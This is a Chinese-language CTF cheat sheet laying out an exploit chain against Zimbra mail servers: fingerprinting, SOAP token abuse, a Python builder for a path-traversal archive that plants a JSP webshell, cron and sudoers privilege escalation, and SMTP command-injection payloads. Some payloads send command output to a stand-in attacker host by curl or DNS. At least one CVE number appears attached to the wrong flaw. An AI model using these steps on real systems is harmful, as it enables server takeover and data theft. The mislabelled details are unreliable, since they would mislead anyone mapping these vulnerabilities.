---
title: 'CTF Web - Zimbra 邮件系统漏洞链'
categories: ["web"]
topics:
  - '端口与服务面（443/7071/25/8080/8443）与版本指纹'
  - 'CVE-2022-27925：mboximport 路径穿越写 JSP webshell'
  - 'CVE-2022-37042 认证绕过与未授权链路串联'
  - 'CVE-2023-37582：cpio 解包提权与 zimbra→root 边界'
  - 'CVE-2024-45519：postjournal 命令注入（未授权）'
  - 'SOAP 接口（/service/soap、/service/admin/soap）与认证模型'
signals:
  - "'Set-Cookie: ZM_TEST=true（Zimbra Web 客户端登录页固定特征）'"
  - '路径 /zimbra/mail、/zimbraAdmin/、/service/soap 返回 200 或 SOAP Fault'
  - 'HTML 中 script/img 引用带 ?v=8.8.15_GA_ 或 ?v=9.0.0_ 版本串'
  - 'SOAP 响应体含 soap:Fault 与 xmlns:soap="http://www.w3.org/2003/05/soap-envelope"'
  - '7071 端口返回 https 管理控制台登录页（标题 Zimbra Administration）'
  - '25 端口 banner 含 ESMTP Postfix 且 EHLO 返回 PIPELINING/STARTTLS'
load_when: '目标出现上述信号、需要判断利用路线时加载本文'
---

# CTF Web - Zimbra 邮件系统漏洞链

> **适用版本**：ZCS 8.6–8.8.15（含各类补丁级别）、ZCS 9.0.x、ZCS 10.0.x；Ubuntu 16.04/18.04/20.04 与 RHEL 7/8 打包差异会影响路径
> **最后更新**：2026-12-13
> **覆盖**：服务面识别、mboximport 路径穿越、认证绕过串联、cpio 提权、postjournal 命令注入、SOAP 认证模型
> **参考**：Zimbra Security Center、Zimbra wiki、zm-mailbox 仓库、NIST NVD、CISA KEV 目录

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

Zimbra 的识别几乎是送的：登录页会种 `ZM_TEST=true`，SOAP 端点会回带命名空间的 Fault，两者组合基本不会误判。真正的时间成本在「认证前还是认证后」这一步——同一个 CVE 在 8.8.15 免费版与 9.0 网络版上的前置条件可能相反。

### 判读（看到 X 说明 Y）

- 看到 `Set-Cookie: ZM_TEST=true` 说明目标是 Zimbra Web 客户端（`/zimbra/`），该 Cookie 与登录态无关，是纯探针。
- 看到 `/zimbra/mail` 302 到 `/zimbra/mail?loginOp=logout` 或直接渲染登录表单，说明 Web 客户端启用且未被反代裁剪。
- 看到 7071 端口返回自签证书的 https 页面，标题 `Zimbra Administration`，说明管理控制台直接暴露，且默认只有 `admin` 账户可登录。
- 看到 8443 返回 404 而 443 正常，说明 nginx 反代在位，mailboxd 的 8080 只在容器/内网可达，无法直连。
- 看到 8080 直接返回 `ZmLogin` 页面，说明反代被绕过，此时 `/service/soap` 的源站行为可能与 443 不同（尤其是 Header 校验）。
- 看到 `/service/soap` 对空 POST 返回 `<soap:Fault>` 且 `faultcode` 为 `soap:Client`，说明 SOAP 处理器存活，可继续构造 `AuthRequest`。
- 看到 `/service/admin/soap` 返回 403 或 `service.AUTH_REQUIRED`，说明管理 SOAP 需要 admin token，普通用户 token 无效。
- 看到 25 端口 `220 host ESMTP Postfix`，且 `EHLO` 回 `PIPELINING`、`SIZE`、`STARTTLS`，说明是 Zimbra 自带 Postfix，`postjournal` 往往同时启用。
- 看到页面资源带 `?v=8.8.15_GA_4567` 这类串，版本精确到 build，可直接对 CVE 表；`?v=9.0.0_` 或 `10.0.` 则走新版分支。
- 看到 `/opt/zimbra/` 路径出现在任何报错里（如 `mailbox.log` 片段、JSP 异常页），说明应用以 `zimbra` 用户运行，写文件后的落地目录就在同级。

### 决策（看到 X → 下一步做什么）

- 拿到版本串 → 先查该 build 是否在 CVE-2022-27925 与 CVE-2024-45519 的影响区间，两条链的前置条件完全不同。
- 7071 可访问且存在弱口令 `admin` → 直接登管理台，用 `mboximport` 的 SOAP 接口，无需认证绕过。
- 7071 不可达但 443 有 `/service/soap` → 走认证绕过（CVE-2022-37042 一类）拿 token，再打 `mboximport`。
- 25 端口开放且 banner 为 Zimbra Postfix → 优先试 postjournal 命令注入（未授权、无回显时用 DNS/HTTP 外带）。
- 已拿到任意文件写 → 落点选 `webapps/zimbra/` 而非 `webapps/zimbraAdmin/`，前者 443 反代直接可达。
- 已拿到 `zimbra` shell 但 flag 在 root 目录 → 走 cpio 解包提权（CVE-2023-37582 一类），而不是找 sudo 配置。
- 只有 IMAP/POP 端口开放 → 试匿名/弱口令取信，转做「邮件内容里的凭据」路线，不要死磕 web。

### 补测清单（按序执行，命中即止）

1. `curl -sI https://target/zimbra/`，看 `ZM_TEST`、`Server`、`X-Frame-Options`。
2. `curl -s -o /dev/null -w '%{http_code}\n' https://target:7071/zimbraAdmin/`。
3. `curl -s https://target/service/soap -d '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"/>' -H 'Content-Type: text/xml'`。
4. `curl -s https://target/zimbra/ | grep -oE '\?v=[0-9A-Za-z._]+' | sort -u | head`。
5. `nmap -sV -p 25,80,110,143,443,465,587,993,995,7071,8080,8443 target`。
6. `printf 'EHLO x\r\nQUIT\r\n' | nc -w3 target 25`，看是否含 `PIPELINING` 并确认 Postfix。
7. `curl -s http://target:8080/zimbra/ -o /dev/null -w '%{http_code}\n'`，验证反代是否可绕。

## 核心知识点

### 服务面与端口职责

- 443/8443：nginx 反代，`/zimbra/` 客户端、`/service/soap` SOAP、`/home/` 用户文件、`/downloads/` 附件下载；8443 是 ZCS 8.7 之后 proxy 的 https 端口。
- 7071：`zimbraAdmin` 管理控制台，走 mailboxd 的 admin servlet；8.8.15 之后部分部署把它收进 nginx 的 `/service/admin/soap`。
- 8080：mailboxd 明文 HTTP，理论上只监听内网/回环；一旦对外即为反代绕过，Header 校验（`X-Forwarded-For`）可能失效。
- 25/465/587：Postfix（`postfix` + `postjournal` + `amavisd`），25 是 `postjournal` 注入的唯一入口。
- 143/993、110/995：Cyrus IMAP/POP3，认证走 saslauthd 或 LDAP。
- 389/636：OpenLDAP（`zimbra` 树），`cn=config` 常带明文口令；7025 是 LMTP。
- 表格：端口/组件/可达性判据。

| 端口 | 组件 | 判据 | 优先级 |
| --- | --- | --- | --- |
| 443 | nginx→mailboxd | `ZM_TEST` Cookie、`/zimbra/` | 高 |
| 7071 | admin console | 自签证书、`Zimbra Administration` | 高 |
| 8080 | mailboxd | 直出 `ZmLogin` | 中（绕过） |
| 25 | Postfix | `ESMTP Postfix`、`PIPELINING` | 高（未授权） |
| 389 | OpenLDAP | `rootDSE` 可匿名读 | 中 |

### SOAP 接口与认证模型

- 端点：`/service/soap`（用户级）、`/service/admin/soap`（管理级）；两者都只接受 POST，`Content-Type: text/xml`。
- 认证请求：`<AuthRequest><account by="name">admin@domain</account><password>xxx</password></AuthRequest>`，成功返回 `<authToken>` 与 `<lifetime>`。
- `authToken` 是 base64 的 `account:expiry:sha1(...)` 结构，后续请求放在 `<context><authToken>...</authToken></context>` 或 `Cookie: ZM_AUTH_TOKEN=`。
- 管理动作（`mboximport`、`CreateAccount`、`GetAccountInfo`）走 admin SOAP，需要 `admin` 权限的 token 或 delegated admin 的对应 right。
- 常见 Fault：`service.AUTH_REQUIRED`（缺 token）、`service.AUTH_EXPIRED`、`service.PARSE_ERROR`（XML 不合法）、`account.NO_SUCH_ACCOUNT`。
- 绕过面：`AuthRequest` 的 `by="id"`/`by="name"` 分支在旧版对大小写与域名后缀处理不一致，可构造 `admin@domain` 与 `ADMIN@domain` 的差异。
- `PreAuth`（预认证）用共享密钥生成 `preauth` 参数，密钥泄露（`/opt/zimbra/conf/` 中 `preauth` key）即可伪造任意用户登录。
- SOAP 的 `<content>` 字段是 base64，二进制写文件类动作都从这里进，长度上限受 nginx `client_max_body_size` 约束。

```bash
# 最小 AuthRequest：确认 SOAP 存活与错误码
curl -s https://target/service/soap -H 'Content-Type: text/xml' --data-binary @- <<'XML'
<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">
  <soap:Body><AuthRequest xmlns="urn:zimbraAccount">
    <account by="name">admin@example.com</account><password>test</password>
  </AuthRequest></soap:Body>
</soap:Envelope>
XML
```

### CVE-2022-27925：mboximport 路径穿越

- 机制：`mboximport` 管理动作接收一个 base64 的 tgz（内含 mbox 文件），服务端解包到用户邮件目录时**信任归档内的条目名**，`../../` 不被清洗，可写到 `webapps/` 下。
- 前置：需要 admin token（或 delegated admin 的 `mboximport` right）；与 CVE-2022-37042 的认证绕过串联后可未授权。
- 落点：8.8.15 的 `/opt/zimbra/jetty_base/webapps/zimbra/`（JSP 直接由 443 的 `/zimbra/` 上下文提供），9.0 为 `/opt/zimbra/mailboxd/webapps/zimbra/`。
- 归档构造要点：条目名用 `../../jetty_base/webapps/zimbra/x.jsp`，同时保留一个正常的 `Inbox` mbox 条目，否则解包前置校验可能失败。
- 覆盖风险：直接覆盖 `web.xml` 会打挂服务，CTF 里优先新增文件；覆盖 `index.jsp` 前先备份内容以便还原。
- 写完后访问 `https://target/zimbra/x.jsp`；返回 404 但 500 含 `java.lang.ClassNotFoundException` 说明路径猜错但 webapp 在。
- 后置：JSP 内容用 `Runtime.getRuntime().exec()` 或冰蝎/哥斯拉的 JSP 马，注意 `zimbra` 用户对 `webapps` 目录有写权限但重启会重打包。
- 判据：`mboximport` 返回 `<mboximportResponse/>` 即解包成功；返回 `service.INVALID_REQUEST` 说明归档格式或 `content` 编码错。

```python
# 构造穿越 tgz（依赖 tarfile）
import tarfile, io, base64
buf = io.BytesIO()
with tarfile.open(fileobj=buf, mode='w:gz') as t:
    data = b'From MAILER-DAEMON\nSubject: x\n\nbody\n'
    for name in ('Inbox', '../../jetty_base/webapps/zimbra/x.jsp'):
        info = tarfile.TarInfo(name); info.size = len(data)
        t.addfile(info, io.BytesIO(data))
print(base64.b64encode(buf.getvalue()).decode())
```

### CVE-2022-37042：认证绕过与链路串联

- 机制：mailboxd 的认证链在处理特定请求头/Token 形态时跳过了签名校验，构造的 `authToken` 可被当作合法 token 使用（旧版对 `AuthToken` 的 `isAdmin` 位校验缺失）。
- 判据：普通用户 token 访问 `/service/admin/soap` 返回 200 而非 `service.AUTH_REQUIRED`，说明权限判定被绕过。
- 串联顺序：先绕过拿 admin 语义的 token → 调 `mboximport` → 写 JSP → 访问 webshell，全程只需 443。
- 版本边界：8.8.15 与 9.0 的脆弱点不同，8.8.15 更依赖 `preauth` 密钥形态，9.0 更依赖 `AuthToken` 解析。
- 失败时回退：`mboximport` 权限不足可改用 `SaveDocumentRequest`/`AddFolderRequest` 的路径参数，或 `ImportContactsRequest` 的文件名参数。
- 排查：`/opt/zimbra/log/mailbox.log` 会记录 `SoapEngine - handler exception`，说明请求到达但参数被拒。

### CVE-2023-37582：cpio 解包提权

- 机制：备份/恢复流程用系统 `cpio` 解包归档，`cpio` 对 `../` 条目不设防（GNU cpio 默认会 strip，但 Zimbra 调用参数未加 `--no-absolute-filenames`），可写任意 root 可写路径。
- 落点优先级：`/etc/cron.d/`、`/etc/sudoers.d/`、`/opt/zimbra/libexec/zmrcd`（由 root 执行）、`/etc/systemd/system/`。
- 前置：已获得 `zimbra` 用户 shell（webshell 或 SSH），因为备份动作需要 `zimbra` 权限触发。
- 判据：`ls -l /etc/cron.d/` 出现新文件且 `crontab -l -u root` 无权限但文件内容为你所写，即提权链成立。
- 时间窗：cron 粒度 1 分钟，CTF 里等 60–90 秒；写 `/etc/sudoers.d/` 更快，但语法错会让 sudo 全局失效。
- 替代：`zmdiaglog` 收集日志时会以 root 读文件，配合符号链接可读 root-only 文件（`/etc/shadow`、flag）。
- 还原：提权后清理 `/etc/cron.d/` 与 `/etc/sudoers.d/` 的新增文件，避免影响后续题目环境。

### CVE-2024-45519：postjournal 命令注入

- 组件：`/opt/zimbra/libexec/postjournal`，由 Postfix 的 `postlog`/`smtpd` 管道调用，负责把 SMTP 事务写入 journal。
- 机制：信封地址/收件人被拼进 shell 命令行，未做转义；SMTP 协议层允许的引号与 `$()` 片段进入 `sh -c`。
- 前置：25 端口可达，`postjournal` 未被禁用（默认启用）；**无需任何认证**，这是它比 mboximport 更值钱的原因。
- 触发：`MAIL FROM:<"$(id>/tmp/x)"@a.com>` 或 `RCPT TO:<a@b$(curl${IFS}...)>`，注意 SMTP 语法对引号与空格的限制，常用 `${IFS}` 代替空格。
- 无回显处理：把命令输出编码进子域做 DNS 外带，或用 `curl http://attacker/$(id|base64 -w0)`；容器内常无 `curl`，退 `wget` 或 `nslookup`。
- 判据：`/tmp/x` 出现且内容为 `uid=...` 即命中；SMTP 返回 250 但不落文件说明该 build 已打补丁（`postjournal_enabled=false`）。
- 稳定性：注入点在 SMTP 事务内，批量发送时保持单连接顺序执行，避免并发导致 journal 写入竞争。

## 攻击链与解题流程

### Step 1 端口与版本收敛

**目的**：确定可达面（443/7071/25/8080）与精确 build，避免拿 9.0 的 payload 打 8.8.15。
**命令**：
```bash
nmap -sV -Pn -p 25,80,110,143,443,465,587,993,995,7071,8080,8443 target -oN nmap.txt
curl -sk https://target/zimbra/ -o zimbra.html -D zimbra.hdr
grep -oiE '\?v=[0-9A-Za-z._]+' zimbra.html | sort -u | head
grep -iE 'ZM_TEST|server:|x-frame' zimbra.hdr
```
**失败分支**：`/zimbra/` 404 时试 `/`、`/mail`、`/home/`；端口全过滤时用 `curl --resolve` 指定 Host 走 CDN 回源，或从 25 端口的 banner 反推版本（`ESMTP Postfix` 与 ZCS 版本无强对应，仅作参考）。

### Step 2 判断认证前/认证后路线

**目的**：决定是打 25 端口的未授权注入，还是先拿 token 打 SOAP。
**命令**：
```bash
curl -sk https://target/service/soap -H 'Content-Type: text/xml' \
  --data '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"><soap:Body><NoOpRequest xmlns="urn:zimbra"/></soap:Body></soap:Envelope>'
printf 'EHLO x\r\nMAIL FROM:<a@b.c>\r\nRCPT TO:<d@e.f>\r\nDATA\r\nSubject: t\r\n\r\nx\r\n.\r\nQUIT\r\n' | nc -w5 target 25
```
**失败分支**：SOAP 返回 404 说明端点不在 443（试 `/service/soap/`、8080）；25 被过滤则回 Step 3；SMTP 回 `554` 说明 `postjournal` 已禁用，走 SOAP 路线。

### Step 3 取 admin token（弱口令或绕过）

**目的**：拿到可调 `mboximport` 的 admin 语义 token。
**命令**：
```bash
# 弱口令
curl -sk https://target/service/soap -H 'Content-Type: text/xml' --data-binary @auth.xml | tee auth.out
grep -oE '<authToken>[^<]+' auth.out | cut -d'>' -f2 > token.txt
# 验证权限：换 admin 端点
curl -sk https://target/service/admin/soap -H 'Content-Type: text/xml' \
  --data "<soap:Envelope xmlns:soap=\"http://www.w3.org/2003/05/soap-envelope\"><soap:Body><GetAccountInfoRequest xmlns=\"urn:zimbraAdmin\"><account by=\"name\">admin@example.com</account></GetAccountInfoRequest></soap:Body></soap:Envelope>" \
  -H "Cookie: ZM_AUTH_TOKEN=$(cat token.txt)"
```
**失败分支**：`service.AUTH_REQUIRED` 时用 `PreAuth`（需要 `preauth` key）或 `AuthRequest by="id"`；全失败转 `mboximport` 的 delegated right 枚举，或回 25 端口走未授权注入。

### Step 4 写 webshell 并验证执行

**目的**：把 token 换成可执行落点，且落点必须能被 443 反代访问到。
**命令**：
```bash
python3 mk_tgz.py > content.b64   # 生成带 ../../ 条目的 tgz
sed "s|__TOKEN__|$(cat token.txt)|; s|__CONTENT__|$(cat content.b64)|" mbox.xml > req.xml
curl -sk https://target/service/admin/soap -H 'Content-Type: text/xml' --data-binary @req.xml
curl -sk "https://target/zimbra/x.jsp?cmd=id" -o out.txt -w '%{http_code}\n'
```
**失败分支**：`service.INVALID_REQUEST` 时检查归档是否含正常 mbox 条目、base64 是否换行；写成功但 404 时枚举 `webapps` 路径（`jetty_base`/`mailboxd`/`jetty`）与上下文（`/zimbra/`/`/zimbraAdmin/`/`/service/`）。

### Step 5 提权与证据固化

**目的**：从 `zimbra` 用户到能读 flag 的权限，并把整条链固化成可复现脚本。
**命令**：
```bash
id; ls -l /opt/zimbra/; cat /opt/zimbra/log/mailbox.log | tail -5
# cpio 提权：写 cron
printf '* * * * * root cp /root/flag /opt/zimbra/flag.txt\n' > /tmp/p
# 通过 vulnerable restore 把它落到 /etc/cron.d/pwn
sleep 70; cat /opt/zimbra/flag.txt
```
**失败分支**：cron 不生效时改 `/etc/sudoers.d/`（`zimbra ALL=(ALL) NOPASSWD:ALL`）或 systemd timer；容器内无 cron 时用 `/opt/zimbra/libexec/zmrcd` 覆盖（root 定期执行），或直接找 `mailbox.log` 里的明文凭据横向。

## 常见变体与绕过

- **8.8.15 与 9.0 落点差异**：`jetty_base` vs `mailboxd`；判据是写入后 443 返回 404 但 500 堆栈里出现 `/opt/zimbra/mailboxd/webapps/`。
- **反代裁剪**：nginx 只转发 `/zimbra/` 与 `/service/`，其余 404；判据是 `webapps/zimbra/` 下的子路径可访问而 `webapps/zimbraAdmin/` 不可。
- **`ZM_TEST` 被清**：安全加固会删该 Cookie；判据是登录页 HTML 含 `ZmLogin` 但响应头无 `ZM_TEST`，仍判 Zimbra。
- **postjournal 半禁用**：`postjournal_enabled=false` 但 `smtpd` 仍拉起进程；判据是 25 端口注入无落文件、`/var/log/zimbra.log` 无 `postjournal` 行。
- **mboximport 权限收窄**：delegated admin 只给 `listAccount`；判据是 `mboximport` 回 `service.PERM_DENIED`，改试 `SaveDocumentRequest`。
- **Token 域校验差异**：`by="name"` 大小写/域名后缀不一致导致认证判定错位；判据是 `admin@example.com` 失败但 `ADMIN@example.com` 返回 token。
- **JSP 马被 CSP 拦**：新版 nginx 对 `/zimbra/` 加 `Content-Security-Policy`；判据是 webshell 返回 200 但页面空白、控制台报 CSP，改走无脚本的纯 Java IO 马。
- **cpio 参数加固**：管理员给 `cpio` 加了 `--no-absolute-filenames`；判据是归档解包后文件落在当前目录而非 `/etc/`。
- **容器化部署**：`/opt/zimbra` 只读挂载；判据是 `touch /opt/zimbra/x` 报 `Read-only file system`，改走 `/tmp` + 定时任务。
- **25 端口出网受限**：命令注入无回显也无外带；判据是 `nc -zv attacker 80` 不通，改用写文件到 web 根再读取。

## 工具与脚本模板

- `nmap -sV -Pn -p 25,80,110,143,443,465,587,993,995,7071,8080,8443 --script smtp-commands target`：一次拿到端口与 SMTP 命令集。
- `curl -sk https://target/zimbra/ -D -`：取 `ZM_TEST` 与版本串，`-k` 跳过自签证书。
- `curl -sk https://target/service/soap --data-binary @req.xml -H 'Content-Type: text/xml'`：SOAP 通用调用，`@` 读文件避免 shell 转义。
- `printf 'EHLO x\r\nQUIT\r\n' | nc -w3 target 25`：确认 Postfix 与 `PIPELINING`。
- `swaks --to victim@target --from attacker@x --server target:25 --body 'test'`：批量投递时比手写 SMTP 稳。
- `smtp-user-enum -M VRFY -U users.txt -t target`：枚举有效邮箱，为 `AuthRequest` 备料。
- `zmprov -l gaa`、`zmprov ga admin@example.com`：拿到 shell 后枚举账户与属性（含 `zimbraPasswordModifiedTime`）。
- `zmlocalconfig -s | grep -iE 'password|preauth|mysql'`：本地配置里的明文口令，提权前必读。
- `zmcontrol status`：确认 mailboxd/nginx/postfix 状态，判断哪些服务被裁剪。
- `tar -tzf x.tgz`：检查穿越条目是否被 tar 规范化（`../` 是否保留）。
- `ysoserial` 不适用（Java 但无已知 POP 链入口），Zimbra 场景优先文件写而非反序列化。
- `hashcat -m 7400 hash.txt rockyou.txt`：拿到 `{SSHA}` 或 `{SHA}` 哈希时的模式选择（7400 对应 SHA1+salt）。

最小验证脚本（依赖 `requests`，只做只读探测与 SMTP banner 抓取）：

```python
import re, socket, sys, requests
B = sys.argv[1].rstrip('/')
H = sys.argv[2] if len(sys.argv) > 2 else 'target'
s = requests.Session(); s.verify = False
r = s.get(f'{B}/zimbra/', timeout=10, allow_redirects=False)
print('status', r.status_code, 'ZM_TEST', 'ZM_TEST' in r.headers.get('Set-Cookie', ''))
print('ver', sorted(set(re.findall(r'\?v=([0-9A-Za-z._]+)', r.text)))[:3])
try:
    with socket.create_connection((H, 25), timeout=5) as c:
        print('smtp', c.recv(200).decode(errors='replace').strip())
        c.sendall(b'EHLO x\r\n'); print(c.recv(400).decode(errors='replace').strip()[:160])
except OSError as e:
    print('smtp', e)
for p in ('/service/soap', '/service/admin/soap'):
    rr = s.post(B + p, data='<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"/>',
                headers={'Content-Type': 'text/xml'}, timeout=10)
    print(p, rr.status_code, 'Fault' in rr.text, len(rr.content))
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `/zimbra/` 302 到 `/zimbra/mail?loginOp=logout` | 未登录访问被重定向，不代表不存在 | 跟 `-L` 看最终登录页，或直接打 `/service/soap` |
| SOAP 返回 404 | 端点在 8080 或路径带尾斜杠 | 试 `/service/soap/`、`http://host:8080/service/soap` |
| `mboximport` 回 `INVALID_REQUEST` | content 非 base64、归档缺 mbox 条目、tgz 被二次压缩 | 用 `tar -tzf` 自检，确认单层 gzip |
| 写成功但 webshell 404 | 落点目录猜错（jetty_base/mailboxd）或上下文不对 | 从 `/opt/zimbra/log/mailbox.log` 的 `DocBase` 反查 |
| 25 端口注入无落文件 | `postjournal` 已禁用或参数被过滤 | 查 `/var/log/zimbra.log`；改试 `RCPT TO` 而非 `MAIL FROM` |
| cpio 提权后 cron 不跑 | 容器无 crond，或文件权限非 644 | 改 `/etc/sudoers.d/`；确认 `ls -l /etc/cron.d/` |
| Token 调用 admin 端点 403 | delegated admin 缺 right，或 token 非 admin 域 | 用 `GetAccountInfoRequest` 先确认 `isAdmin` |
| 443 与 8080 行为不一致 | nginx 改了 Header/路径 | 全程用 443 复现，8080 仅作对照 |

- 验证：`ZM_TEST=true` 与 `/zimbra/` 登录页同时出现，才算 Zimbra 判定成立（单独 Cookie 可能被别的应用复用）。
- 验证：`mboximport` 返回空 `<mboximportResponse/>` 且落地文件 `ls -l` 时间戳更新，才算写入成功；仅 200 不算。
- 验证：webshell 执行 `id` 返回 `uid=... (zimbra)`，才算代码执行；页面回显 200 但内容是登录页则说明落点被重定向。
- 验证：cpio 提权后 `id` 为 `uid=0`，或能 `cat /root/flag`，才算提权成功；`sudo -l` 有 NOPASSWD 条目不等于能执行。
- 验证：postjournal 注入用 `sleep 5` 观察 SMTP 会话延迟 ≥5s，才算命令真执行（写文件可能因权限失败）。

## 进阶方向

- 对比 8.8.15 与 9.0 的 `mboximport` 解包实现：反编译 `mboximport` 相关 jar（`zimbrastore.jar`），确认 `../` 是 unzip 前还是 unzip 后被清洗。
- `preauth` 密钥的生成与校验路径：验证 `zmprov gcf zimbraPreAuthKey` 泄露后能否离线伪造任意用户 token。
- nginx 反代的 `client_max_body_size` 与 JSP 马体积关系：测 1MB/10MB 归档的上传边界，找可用的最大 payload。
- Zimbra 的 `saslauthd` 与 LDAP 绑定：验证匿名 bind 是否能读到 `userPassword`，走「不写 webshell 直接读凭据」路线。
- cpio 提权的替代路径：`zmdiaglog` 的 symlink 跟随、`zmrrdfetch` 的命令参数、`zmcertmgr` 的临时文件竞争，逐个做最小复现。
- postjournal 的注入字符集边界：系统测 `$()`、反引号、`${IFS}`、`%0a` 在 SMTP 信封字段中的存活情况，产出一张字符可用性表。
- 容器化 Zimbra 的只读根文件系统：验证 `/opt/zimbra` 只读时，`/tmp` + `cron`/`systemd` 是否仍可达 root。

## 参考来源

- Zimbra Security Center（官方安全公告汇总）：https://wiki.zimbra.com/wiki/Security_Center （访问于 2026-12-13）
- Zimbra 官方文档 wiki：https://wiki.zimbra.com/wiki/Zimbra_Collaboration_Suite （访问于 2026-12-13）
- zm-mailbox 源码仓库：https://github.com/Zimbra/zm-mailbox （访问于 2026-12-13）
- Zimbra SOAP API 文档（wiki）：https://wiki.zimbra.com/wiki/SOAP_API_Reference_Material_Beginning_with_ZCS_8 （访问于 2026-12-13）
- NIST NVD（CVE 详情检索入口）：https://nvd.nist.gov/vuln/search （访问于 2026-12-13）
- CISA 已知被利用漏洞目录：https://www.cisa.gov/known-exploited-vulnerabilities-catalog （访问于 2026-12-13）
- Postfix 官方文档（`postjournal`/`smtpd` 配置）：https://www.postfix.org/documentation.html （访问于 2026-12-13）
- RFC 5321（SMTP 协议，信封语法边界）：https://datatracker.ietf.org/doc/html/rfc5321 （访问于 2026-12-13）
